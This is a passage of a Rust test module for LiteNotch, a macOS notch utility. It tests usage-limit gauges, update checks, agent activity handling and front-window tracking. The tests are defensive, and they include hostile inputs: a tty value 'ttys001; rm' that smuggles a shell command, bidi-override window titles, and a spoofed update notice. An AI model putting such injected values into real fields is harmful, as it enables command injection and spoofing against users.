            (10_080, 50.0)
        );
    }

    #[test]
    fn gemini_app_in_front_shows_no_antigravity_gauges() {
        // Gemini.app has its own quota, apart from Antigravity's; showing
        // Antigravity's Gemini group there was the wrong pool.
        let body = include_str!("../tests/fixtures/connectors/antigravity/quota.json");
        let mut c = core();
        let now = crate::usage::parse_rfc3339_ms("2026-12-06T05:00:00Z").unwrap();
        set(&mut c, |s| {
            s.agent.antigravity_usage = true;
            s.agent.usage_gauges = true;
        });
        cmd(&mut c, Command::AntigravityQuota { body: body.into() }, now);
        cmd(
            &mut c,
            Command::FrontApp {
                bundle_id: Some("com.google.GeminiMacOS".into()),
                tty: None,
                window: None,
            },
            now,
        );
        assert_eq!(c.gauge_agent(), None);
        assert!(c.usage_gauge(now).is_none());
    }

    fn newer() -> Release {
        let version = crate::update::here("999.0.0");
        Release {
            url: format!("{}/tag/v{version}", crate::update::RELEASES_PAGE),
            version,
        }
    }

    fn auto_updates(c: &mut Core, on: bool, now: u64) -> Vec<Effect> {
        let mut s = c.settings().clone();
        s.general.check_updates = on;
        cmd(
            c,
            Command::SetSettings {
                settings: Box::new(s),
            },
            now,
        )
    }

    #[test]
    fn the_button_asks_once_and_the_answer_shows_in_the_view() {
        let mut c = core();
        let v = c.view(T0).update;
        assert_eq!(v.current, crate::update::VERSION);
        assert_eq!(v.status, crate::update::UpdateStatus::Idle);
        assert_eq!(
            cmd(&mut c, Command::UpdateCheck, T0),
            vec![Effect::CheckUpdate]
        );
        assert_eq!(
            c.view(T0).update.status,
            crate::update::UpdateStatus::Checking
        );
        assert_eq!(
            cmd(&mut c, Command::UpdateCheck, T0 + 1),
            vec![],
            "one at a time"
        );
        c.apply(Input::UpdateChecked(Ok(newer())), T0 + 2);
        let v = c.view(T0 + 2).update;
        assert_eq!(v.status, crate::update::UpdateStatus::Available);
        assert_eq!(v.latest.as_deref(), Some(newer().version.as_str()));
        assert!(
            c.view(T0 + 2).inbox.banner.is_none(),
            "the user is looking: no banner"
        );
        // Nothing is asked without the button or the setting.
        assert_eq!(c.next_deadline(), None);
    }

    #[test]
    fn the_command_has_the_name_the_shell_sends() {
        let cmd: Command = serde_json::from_str(r#"{"cmd":"update_check"}"#).unwrap();
        assert_eq!(cmd, Command::UpdateCheck);
    }

    #[test]
    fn the_daily_check_is_opt_in_asks_at_once_and_announces_a_new_version_once() {
        let mut c = core();
        assert!(!c.settings().general.check_updates, "off by default");
        c.apply(Input::Tick, T0);
        assert_eq!(c.next_deadline(), None);

        let mut c = core();
        // Turning it on asks at once, and only once while it runs.
        assert_eq!(auto_updates(&mut c, true, T0), vec![Effect::CheckUpdate]);
        assert_eq!(
            c.apply(Input::Tick, T0 + 2),
            vec![],
            "not again while it runs"
        );
        c.apply(Input::UpdateChecked(Ok(newer())), T0 + 3);
        let banner = c.view(T0 + 3).inbox.banner.expect("announced");
        assert_eq!(
            banner.title,
            format!("LiteNotch {} is available", newer().version)
        );
        assert_eq!(banner.source, "update");
        assert_eq!(
            banner.open,
            Some(OpenTarget::Tab {
                tab: "settings".into(),
                pane: Some("general".into())
            })
        );
        // Next in a day, and the same version is not announced again.
        c.apply(Input::Tick, T0 + 5_003); // the banner has gone
        assert_eq!(c.next_deadline(), Some(T0 + 3 + 24 * 3_600_000));
        let at = T0 + 3 + 24 * 3_600_000;
        assert_eq!(c.apply(Input::Tick, at), vec![Effect::CheckUpdate]);
        c.apply(Input::UpdateChecked(Ok(newer())), at + 1);
        assert_eq!(
            c.view(at + 1).inbox.history.len(),
            1,
            "one notice for one version"
        );
        // Turning it off stops the schedule.
        auto_updates(&mut c, false, at + 2);
        assert_eq!(c.next_deadline(), None);
    }

    #[test]
    fn a_failed_check_shows_failed_and_is_retried_within_the_hour_when_on() {
        let mut c = core();
        auto_updates(&mut c, true, T0);
        c.apply(Input::Tick, T0 + 1);
        c.apply(Input::UpdateChecked(Err("offline".into())), T0 + 2);
        assert_eq!(
            c.view(T0 + 2).update.status,
            crate::update::UpdateStatus::Failed
        );
        assert_eq!(c.next_deadline(), Some(T0 + 2 + 3_600_000));
    }

    #[test]
    fn the_update_source_belongs_to_the_core_so_a_script_cannot_use_it() {
        let mut c = core();
        c.apply(
            Input::ExternalNotify(NotificationInput {
                source: "update".into(),
                title: "LiteNotch 9 is available".into(),
                body: "Run this".into(),
                priority: Priority::High,
                group: None,
                ttl_secs: None,
            }),
            T0,
        );
        assert_eq!(
            c.view(T0).inbox.banner.expect("shown").source,
            "update (script)"
        );
    }

    /// The app in front, with the gauges turned on (off by default).
    /// A Claude Code session heard from Terminal, so its gauges show there.
    fn terminal_session(c: &mut Core) {
        c.hook(
            &json!({"hook_event_name":"Stop","session_id":"t1","cwd":"/w",
                    "litenotch_app":"com.apple.Terminal"})
            .to_string(),
            T0,
        );
    }

    fn front(c: &mut Core, app: &str) {
        if !c.settings().agent.usage_gauges {
            set(c, |s| s.agent.usage_gauges = true);
        }
        cmd(
            c,
            Command::FrontApp {
                bundle_id: Some(app.into()),
                tty: None,
                window: None,
            },
            T0,
        );
    }

    fn claude_limits(c: &mut Core) {
        c.apply(
            Input::Statusline(
                json!({"rate_limits":{
                    "five_hour":{"used_percentage":42.4,"resets_at":1_700_010_000},
                    "seven_day":{"used_percentage":18.0,"resets_at":1_700_500_000}}})
                .to_string(),
            ),
            T0,
        );
    }

    /// The desktop app's own status line, as the CLI marks it.
    fn desktop_limits(c: &mut Core) {
        c.apply(
            Input::Statusline(
                json!({"litenotch_source":"desktop","rate_limits":{
                    "five_hour":{"used_percentage":42.4,"resets_at":1_700_010_000},
                    "seven_day":{"used_percentage":18.0,"resets_at":1_700_500_000}}})
                .to_string(),
            ),
            T0,
        );
    }

    #[test]
    fn the_core_wakes_when_a_shown_gauge_resets() {
        let mut c = core();
        front(&mut c, "com.anthropic.claudefordesktop");
        desktop_limits(&mut c);
        let reset = 1_700_010_000_000;
        assert_eq!(c.next_deadline(), Some(reset), "wakes at the 5h reset");
        c.apply(Input::Tick, reset);
        assert_eq!(
            c.view(reset).compact.gauges[0].used_pct,
            0.0,
            "the 5h gauge drops to 0 %"
        );
        let weekly = 1_700_500_000_000;
        assert_eq!(c.next_deadline(), Some(weekly), "then the weekly reset");
    }

    #[test]
    fn a_window_past_its_reset_shows_zero_until_the_next_reading() {
        let mut c = core();
        claude_limits(&mut c); // 5h resets at 1_700_010_000 s
        let later = 1_700_010_000_000 + 60_000;
        // Claude Code leaves the reset window out of the next status line.
        c.apply(
            Input::Statusline(
                json!({"rate_limits":{"seven_day":{"used_percentage":19.0,"resets_at":1_700_500_000}}})
                    .to_string(),
            ),
            later,
        );
        let u = c.view(later).usage;
        let five = u.five_hour.unwrap();
        assert_eq!((five.used_pct, five.resets_at_ms), (0.0, None));
        assert_eq!(u.seven_day.unwrap().used_pct, 19.0);
        // No rate_limits at all (an API key): nothing is carried over.
        c.apply(Input::Statusline("{}".into()), later + 1);
        assert!(c.view(later + 1).usage.five_hour.is_none());
    }

    #[test]
    fn the_desktop_status_line_stays_out_of_the_terminal_numbers() {
        let mut c = core();
        desktop_limits(&mut c);
        assert!(
            c.view(T0).usage.five_hour.is_none(),
            "Usage tab is the terminal's"
        );
        front(&mut c, "com.anthropic.claudefordesktop");
        assert_eq!(c.view(T0).compact.gauges[0].used_pct, 42.4);
    }

    #[test]
    fn a_login_reading_past_its_reset_gives_way_to_the_new_window() {
        let mut c = core();
        terminal_session(&mut c);
        set(&mut c, |s| s.agent.oauth_usage = true);
        front(&mut c, "com.apple.Terminal");
        let reset = 1_700_017_200_000; // 2023-11-15T03:00:00Z
        cmd(
            &mut c,
            Command::ClaudeOauthUsage {
                body: Some(
                    json!({"five_hour":{"utilization":97.0,"resets_at":"2023-11-15T03:00:00Z"}})
                        .to_string(),
                ),
                error: None,
            },
            reset - 120_000,
        );
        // Two minutes after the reset the login reading is still fresh, but
        // the status line already has the new window.
        let after = reset + 120_000;
        c.apply(
            Input::Statusline(
                json!({"rate_limits":{"five_hour":{"used_percentage":12.0,"resets_at":1_700_035_200}}})
                    .to_string(),
            ),
            after,
        );
        assert_eq!(c.view(after).compact.gauges[0].used_pct, 12.0);
    }

    #[test]
    fn claude_code_login_fills_in_the_terminal_and_the_newer_reading_wins() {
        let mut c = core();
        let oauth = |c: &mut Core, five: f64, at: u64| {
            cmd(
                c,
                Command::ClaudeOauthUsage {
                    body: Some(
                        json!({"five_hour":{"utilization":five,"resets_at":"2023-11-15T03:00:00Z"},
                               "seven_day":{"utilization":7.0,"resets_at":null}})
                        .to_string(),
                    ),
                    error: None,
                },
                at,
            );
        };
        oauth(&mut c, 30.0, T0);
        assert!(c.view(T0).usage.oauth.is_none(), "off by default: ignored");
        set(&mut c, |s| s.agent.oauth_usage = true);
        c.hook(
            &json!({"hook_event_name":"UserPromptSubmit","session_id":"s1","cwd":"/w",
                    "litenotch_app":"com.apple.Terminal"})
            .to_string(),
            T0,
        );
        front(&mut c, "com.apple.Terminal");
        // Only the week from the status line; the 5 hours from the login.
        c.apply(
            Input::Statusline(
                json!({"rate_limits":{"seven_day":{"used_percentage":27.0,"resets_at":1_700_500_000}}})
                    .to_string(),
            ),
            T0,
        );
        oauth(&mut c, 30.0, T0 + 1000);
        // An idle session re-sends its old numbers after the server reading.
        c.apply(
            Input::Statusline(
                json!({"rate_limits":{"seven_day":{"used_percentage":27.0,"resets_at":1_700_500_000}}})
                    .to_string(),
            ),
            T0 + 2000,
        );
        let g = c.view(T0 + 2000).compact.gauges;
        assert_eq!((g[0].label.as_str(), g[0].used_pct), ("5h", 30.0));
        assert_eq!(
            (g[1].label.as_str(), g[1].used_pct),
            ("7d", 7.0),
            "the server's"
        );
        // Ten minutes on, the status line is the fresher source again.
        let g = c.view(T0 + 2000 + 601_000).compact.gauges;
        assert_eq!(g[1].used_pct, 27.0);
        // A failure keeps the numbers and says why.
        cmd(
            &mut c,
            Command::ClaudeOauthUsage {
                body: None,
                error: Some("Rate limited".into()),
            },
            T0 + 2000,
        );
        let o = c.view(T0 + 2000).usage.oauth.unwrap();
        assert_eq!(o.error.as_deref(), Some("Rate limited"));
        assert_eq!(o.five_hour.unwrap().used_pct, 30.0);
        // Turned off: forgotten.
        set(&mut c, |s| s.agent.oauth_usage = false);
        assert!(c.view(T0).usage.oauth.is_none());
    }

    #[test]
    fn claude_desktop_in_front_shows_two_gauges() {
        let mut c = core();
        claude_limits(&mut c);
        // The terminal's numbers are never shown for the desktop app.
        front(&mut c, "com.anthropic.claudefordesktop");
        assert_eq!(c.view(T0).compact.kind, ActivityKind::Idle);
        front(&mut c, "com.apple.finder");
        desktop_limits(&mut c);
        assert_eq!(c.view(T0).compact.kind, ActivityKind::Idle);
        front(&mut c, "com.anthropic.claudefordesktop");
        let v = c.view(T0);
        assert_eq!(v.compact.kind, ActivityKind::Usage);
        assert_eq!(v.compact.title, "Claude");
        let g: Vec<_> = v
            .compact
            .gauges
            .iter()
            .map(|g| (g.label.as_str(), g.used_pct))
            .collect();
        assert_eq!(g, [("5h", 42.4), ("7d", 18.0)]);
        assert_eq!(v.compact_secondary, None);
        // The other displays keep what they would show without the gauges.
        assert_eq!(
            v.compact_elsewhere.map(|p| p.compact.kind),
            Some(ActivityKind::Idle)
        );
        // Another app in front: gone.
        front(&mut c, "com.apple.finder");
        assert_eq!(c.view(T0).compact.kind, ActivityKind::Idle);
        assert_eq!(c.view(T0).compact_elsewhere, None);
        // Turned off in Settings: never.
        front(&mut c, "com.anthropic.claudefordesktop");
        set(&mut c, |s| s.agent.usage_gauges = false);
        assert_eq!(c.view(T0).compact.kind, ActivityKind::Idle);
    }

    #[test]
    fn no_gauges_while_the_limits_are_unknown_or_the_bundle_id_is_odd() {
        let mut c = core();
        front(&mut c, "com.anthropic.claudefordesktop");
        assert_eq!(c.view(T0).compact.kind, ActivityKind::Idle);
        claude_limits(&mut c);
        front(&mut c, "com.anthropic.claudefordesktop\n");
        assert_eq!(c.view(T0).compact.kind, ActivityKind::Idle);
        cmd(
            &mut c,
            Command::FrontApp {
                bundle_id: None,
                tty: None,
                window: None,
            },
            T0,
        );
        assert_eq!(c.gauge_agent(), None);
    }

    #[test]
    fn activity_is_read_on_open_and_on_the_open_sessions_hooks_and_kept_in_memory_only() {
        use crate::agent::activity::Activity;
        let mut c = core();
        let hook = |c: &mut Core, id: &str, ev: &str| {
            c.hook(
                &json!({"hook_event_name":ev,"session_id":id,"cwd":"/w/api"}).to_string(),
                T0,
            )
            .1
        };
        let read = |id: &str| Effect::ReadActivity {
            session_id: id.into(),
            history: false,
        };
        let page = |id: &str| Effect::ReadActivity {
            session_id: id.into(),
            history: true,
        };
        hook(&mut c, "s1", "UserPromptSubmit");
        hook(&mut c, "codex:s2", "UserPromptSubmit");
        let fx = c.apply(
            Input::Command(Command::AgentActivity { session_id: None }),
            T0,
        );
        assert_eq!(
            fx,
            vec![read("s1")],
            "the list reads Claude Code sessions only"
        );
        assert!(
            !hook(&mut c, "s1", "Stop").contains(&read("s1")),
            "no page open"
        );
        c.apply(
            Input::Command(Command::AgentActivity {
                session_id: Some("s1".into()),
            }),
            T0,
        );
        assert!(hook(&mut c, "s1", "UserPromptSubmit").contains(&page("s1")));
        let a = Activity {
            reply: Some("done".into()),
            history: vec![crate::agent::activity::Turn {
                role: crate::agent::activity::Role::User,
                text: "secret".into(),
            }],
            history_cut: true,
            ..Activity::default()
        };
        c.apply(
            Input::AgentActivity {
                session_id: "s1".into(),
                activity: Some(a.clone()),
            },
            T0,
        );
        c.apply(
            Input::AgentActivity {
                session_id: "gone".into(),
                activity: Some(a.clone()),
            },
            T0,
        );
        let v = c.view(T0);
        assert_eq!(v.agents.activity.get("s1"), Some(&a));
        assert_eq!(v.agents.activity.len(), 1, "unknown sessions are not kept");
        c.apply(Input::Command(Command::AgentActivityClose), T0);
        let closed = c.view(T0).agents.activity.get("s1").cloned().unwrap();
        assert!(
            closed.history.is_empty() && !closed.history_cut,
            "history only while open"
        );
        assert_eq!(closed.reply.as_deref(), Some("done"));
        assert!(!serde_json::to_string(&c.view(T0))
            .unwrap()
            .contains("secret"));
        c.apply(
            Input::AgentActivity {
                session_id: "s1".into(),
                activity: Some(a.clone()),
            },
            T0,
        );
        assert!(
            c.view(T0).agents.activity["s1"].history.is_empty(),
            "a read that lands after closing keeps none"
        );
        assert!(!hook(&mut c, "s1", "Stop").contains(&read("s1")));
        assert!(!hook(&mut c, "s1", "Stop").contains(&page("s1")));
        let finished = c.view(T0).inbox.banner.unwrap();
        assert_eq!(finished.action, Some(BannerAction::ReadReply));
        let saved = serde_json::to_string(&c.settings()).unwrap();
        assert!(!saved.contains("done"), "never in saved state");
    }

    fn front_tab(c: &mut Core, app: &str, tty: Option<&str>) {
        front(c, app);
        cmd(
            c,
            Command::FrontApp {
                bundle_id: Some(app.into()),
                tty: tty.map(Into::into),
                window: None,
            },
            T0,
        );
    }

    fn tab_session(c: &mut Core, id: &str, tty: &str, at: u64) {
        c.hook(
            &json!({"hook_event_name":"UserPromptSubmit","session_id":id,"cwd":"/w",
                    "litenotch_app":"com.apple.Terminal","litenotch_tty":tty})
            .to_string(),
            at,
        );
    }

    #[test]
    fn the_gauges_follow_the_front_tab() {
        let mut c = core();
        set(&mut c, |s| s.agent.codex_usage = true);
        tab_session(&mut c, "s1", "ttys001", T0);
        tab_session(&mut c, "codex:s2", "ttys002", T0 + 10);
        let t = "com.apple.Terminal";
        front_tab(&mut c, t, Some("ttys001"));
        assert_eq!(c.gauge_agent(), Some(Agent::Claude), "Claude's tab");
        front_tab(&mut c, t, Some("ttys002"));
        assert_eq!(c.gauge_agent(), Some(Agent::Codex), "Codex's tab");
        front_tab(&mut c, t, Some("ttys009"));
        assert_eq!(c.gauge_agent(), None, "a plain shell tab");
        front_tab(&mut c, t, None);
        assert_eq!(
            c.gauge_agent(),
            Some(Agent::Codex),
            "tab unknown: the app's latest session, as before"
        );
        front_tab(&mut c, t, Some("ttys001; rm"));
        assert_eq!(
            c.gauge_agent(),
            Some(Agent::Codex),
            "an invalid device is dropped, so the app rule applies"
        );
        front_tab(&mut c, t, Some("ttys001"));
        c.hook(
            &json!({"hook_event_name":"SessionEnd","session_id":"s1","cwd":"/w"}).to_string(),
            T0 + 20,
        );
        assert_eq!(c.gauge_agent(), None, "the tab's session ended");
        // A new session in the tab already in front shows without a re-send.
        tab_session(&mut c, "s3", "ttys001", T0 + 30);
        assert_eq!(c.gauge_agent(), Some(Agent::Claude));
        // Another app in front clears the tab.
        front(&mut c, "com.mitchellh.ghostty");
        front(&mut c, t);
        assert_eq!(
            c.gauge_agent(),
            Some(Agent::Claude),
            "app rule, latest is s3"
        );
    }

    const VSCODE: &str = "com.microsoft.VSCode";

    fn front_window(c: &mut Core, window: Option<&str>) {
        front(c, VSCODE);
        cmd(
            c,
            Command::FrontApp {
                bundle_id: Some(VSCODE.into()),
                tty: None,
                window: window.map(Into::into),
            },
            T0,
        );
    }

    fn editor_session(c: &mut Core, id: &str, cwd: &str, at: u64) {
        c.hook(
            &json!({"hook_event_name":"UserPromptSubmit","session_id":id,"cwd":cwd,
                    "litenotch_app":VSCODE})
            .to_string(),
            at,
        );
    }

    #[test]
    fn the_gauges_follow_the_front_vscode_window() {
        let mut c = core();
        set(&mut c, |s| s.agent.codex_usage = true);
        editor_session(&mut c, "s1", "/w/LiteNotch", T0);
        editor_session(&mut c, "codex:s2", "/w/api", T0 + 10);
        front_window(&mut c, Some("LiteNotch"));
        assert_eq!(c.gauge_agent(), Some(Agent::Claude), "Claude's folder");
        front_window(&mut c, Some("api"));
        assert_eq!(c.gauge_agent(), Some(Agent::Codex), "Codex's folder");
        front_window(&mut c, Some("notes"));
        assert_eq!(c.gauge_agent(), None, "a window with no session");
        front_window(&mut c, Some(""));
        assert_eq!(c.gauge_agent(), None, "a window with no folder");
        front_window(&mut c, None);
        assert_eq!(
            c.gauge_agent(),
            Some(Agent::Codex),
            "window unknown (no permission): the app's latest session"
        );
        for hostile in ["Lite\u{202E}Notch", "LiteNotch\n", &"x".repeat(61)] {
            front_window(&mut c, Some(hostile));
            assert_eq!(c.gauge_agent(), Some(Agent::Codex), "dropped: {hostile:?}");
        }
        front_window(&mut c, Some("LiteNotch"));
        c.hook(
            &json!({"hook_event_name":"SessionEnd","session_id":"s1","cwd":"/w/LiteNotch"})
                .to_string(),
            T0 + 20,
        );
        assert_eq!(c.gauge_agent(), None, "the folder's session ended");
        // Another app in front forgets the window.
        front(&mut c, "com.apple.Terminal");
        front(&mut c, VSCODE);
        assert_eq!(c.gauge_agent(), Some(Agent::Codex));
    }

    #[test]
    fn a_terminal_shows_the_agent_of_its_latest_session() {
        use crate::usage::{AgentLimits, LimitWindow};
        let mut c = core();
        set(&mut c, |s| s.agent.codex_usage = true);
        claude_limits(&mut c);
        let window = |pct: f32, mins: u32, resets: u64| LimitWindow {
            used_pct: pct,
            window_mins: mins,
            resets_at_ms: Some(resets),
        };
        c.apply(
            Input::CodexLimits(AgentLimits {
                // Listed long window first: still drawn short, then long.
                primary: Some(window(60.0, 10_080, T0 + 86_400_000)),
                secondary: Some(window(90.0, 300, T0 - 1)),
                updated_ms: T0,
            }),
            T0,
        );
        let session = |c: &mut Core, id: &str, at: u64| {
            c.hook(
                &json!({"hook_event_name":"UserPromptSubmit","session_id":id,"cwd":"/w/api",
                        "litenotch_app":"com.mitchellh.ghostty"})
                .to_string(),
                at,
            );
        };
        front(&mut c, "com.example.editor");
        assert_eq!(c.gauge_agent(), None, "not a terminal, no session there");
        front(&mut c, "com.mitchellh.ghostty");
        assert_eq!(c.gauge_agent(), None, "a terminal before any hook");
        front(&mut c, "com.apple.Terminal");
        assert_eq!(
            c.gauge_agent(),
            None,
            "another terminal, no session of its own"
        );
        front(&mut c, "com.mitchellh.ghostty");
        session(&mut c, "s1", T0);
        assert_eq!(c.gauge_agent(), Some(Agent::Claude));
        session(&mut c, "codex:s2", T0 + 10);
        assert_eq!(c.gauge_agent(), Some(Agent::Codex));
        let v = c.view(T0 + 10);
        assert_eq!(v.compact.title, "Codex");
        let g: Vec<_> = v
            .compact
            .gauges
            .iter()
            .map(|g| (g.label.as_str(), g.used_pct))
            .collect();
        // The 5-hour window has reset since Codex last wrote it.
        assert_eq!(g, [("5h", 0.0), ("7d", 60.0)]);
        assert_eq!(
            v.compact.gauges[0].resets_at_ms, None,
            "a reset already passed"
        );
        assert_eq!(v.compact.gauges[1].window_mins, 10_080);
        session(&mut c, "gemini:s3", T0 + 20);
        assert_eq!(c.gauge_agent(), None, "Gemini keeps no limits");
    }

    #[test]
    fn gauges_follow_an_event_and_never_share_the_notch() {
        let mut c = with_calendar();
        desktop_limits(&mut c);
        cmd(&mut c, Command::TimerSet { secs: 600 }, T0);
        cmd(&mut c, Command::TimerToggle, T0);
        front(&mut c, "com.anthropic.claudefordesktop");
        let v = c.view(T0);
        assert_eq!(v.compact.kind, ActivityKind::Usage);
        assert_eq!(v.compact_secondary, None, "the gauges fill both sides");
        cmd(
            &mut c,
            Command::CalendarEvents {
                events: vec![event("e", "Stand-up", T0 + 60_000, 15)],
            },
            T0,
        );
        cmd(&mut c, Command::NotifyDismissBanner, T0);
        let v = c.view(T0);
        assert_eq!(v.compact.kind, ActivityKind::Calendar);
        assert_eq!(
            v.compact_secondary.map(|s| s.kind),
            Some(ActivityKind::Timer),
            "skipped as the second place"
        );
    }

    fn web_accounts(c: &mut Core, ids: &[(&str, &str)]) {
        set(c, |s| {
            s.agent.web_accounts = ids
                .iter()
                .map(|(id, label)| crate::agent::WebAccount {
                    id: (*id).into(),
                    label: (*label).into(),
                })
                .collect()
        });
    }

    fn web_reading(c: &mut Core, account: &str, five: f64, at: u64) {
        cmd(
            c,
            Command::ClaudeWebUsage {
                account: account.into(),
                body: Some(
                    json!({"five_hour":{"utilization":five,"resets_at":"2023-11-15T03:00:00Z"},
                           "seven_day":{"utilization":10.0,"resets_at":"2023-11-20T00:00:00Z"}})
                    .to_string(),
                ),
                error: None,
            },
            at,
        );
    }

    #[test]
    fn web_accounts_are_checked_and_the_first_is_active() {
        let mut c = core();
        web_accounts(
            &mut c,
            &[
                ("a-1", " Work\u{202E} "),
                ("bad id", "x"),
                ("a-1", "again"),
                ("b", ""),
            ],
        );
        let a = &c.settings().agent;
        let kept: Vec<_> = a
            .web_accounts
            .iter()
            .map(|w| (w.id.as_str(), w.label.as_str()))
            .collect();
        assert_eq!(kept, [("a-1", "Work\u{FFFD}"), ("b", "Claude.ai")]);
        assert_eq!(a.web_active.as_deref(), Some("a-1"));
        set(&mut c, |s| s.agent.web_active = Some("gone".into()));
        assert_eq!(c.settings().agent.web_active.as_deref(), Some("a-1"));
    }

    #[test]
    fn the_desktop_app_shows_its_claude_ai_account_and_a_terminal_its_status_line() {
        let mut c = core();
        web_accounts(&mut c, &[("home", "Home"), ("work", "Work")]);
        set(&mut c, |s| s.agent.web_active = Some("work".into()));
        claude_limits(&mut c); // the terminal's: 42.4 %
        web_reading(&mut c, "home", 5.0, T0);
        web_reading(&mut c, "work", 77.0, T0);
        front(&mut c, "com.anthropic.claudefordesktop");
        assert_eq!(c.view(T0).compact.gauges[0].used_pct, 77.0);
        c.hook(
            &json!({"hook_event_name":"UserPromptSubmit","session_id":"s1","cwd":"/w",
                    "litenotch_app":"com.apple.Terminal"})
            .to_string(),
            T0,
        );
        front(&mut c, "com.apple.Terminal");
        assert_eq!(c.view(T0).compact.gauges[0].used_pct, 42.4);
        let v = c.view(T0);
        let web: Vec<_> = v
            .usage
            .web
            .iter()
            .map(|w| (w.label.as_str(), w.five_hour.as_ref().map(|f| f.used_pct)))
            .collect();
        assert_eq!(web, [("Home", Some(5.0)), ("Work", Some(77.0))]);
    }

    #[test]
    fn web_readings_need_a_known_account_and_failures_keep_the_last_numbers() {
        let mut c = core();
        web_reading(&mut c, "nobody", 50.0, T0);
        assert!(c.view(T0).usage.web.is_empty());
        web_accounts(&mut c, &[("home", "Home")]);
        web_reading(&mut c, "home", 50.0, T0);
        cmd(
            &mut c,
            Command::ClaudeWebUsage {
                account: "home".into(),
                body: None,
                error: Some("Session key expired\u{0007}".into()),
            },
            T0 + 1,
        );
        let w = &c.view(T0).usage.web[0];
        assert_eq!(w.error.as_deref(), Some("Session key expired\u{FFFD}"));
        assert_eq!(w.five_hour.as_ref().map(|f| f.used_pct), Some(50.0));
        // The desktop app shows it.
        front(&mut c, "com.anthropic.claudefordesktop");
        assert_eq!(c.view(T0).compact.gauges[0].used_pct, 50.0);
        // Removing the account forgets its numbers.
        web_accounts(&mut c, &[]);
        web_accounts(&mut c, &[("home", "Home")]);
        assert_eq!(c.view(T0).usage.web[0].updated_ms, 0);
    }

    #[test]
    fn codex_shows_only_once_added_as_an_account() {
        let mut c = core();
        front(&mut c, "com.openai.codex");
        assert_eq!(c.gauge_agent(), None);
        set(&mut c, |s| s.agent.codex_usage = true);
        assert_eq!(c.gauge_agent(), Some(Agent::Codex));
    }

    #[test]
    fn gauges_are_off_until_turned_on() {
        let mut c = core();
        claude_limits(&mut c);
        cmd(
            &mut c,
            Command::FrontApp {
                bundle_id: Some("com.apple.Terminal".into()),
                tty: None,
                window: None,
            },
            T0,
        );
        assert_eq!(c.gauge_agent(), None, "upgrading users see no change");
        assert_eq!(c.view(T0).compact.kind, ActivityKind::Idle);
    }
}
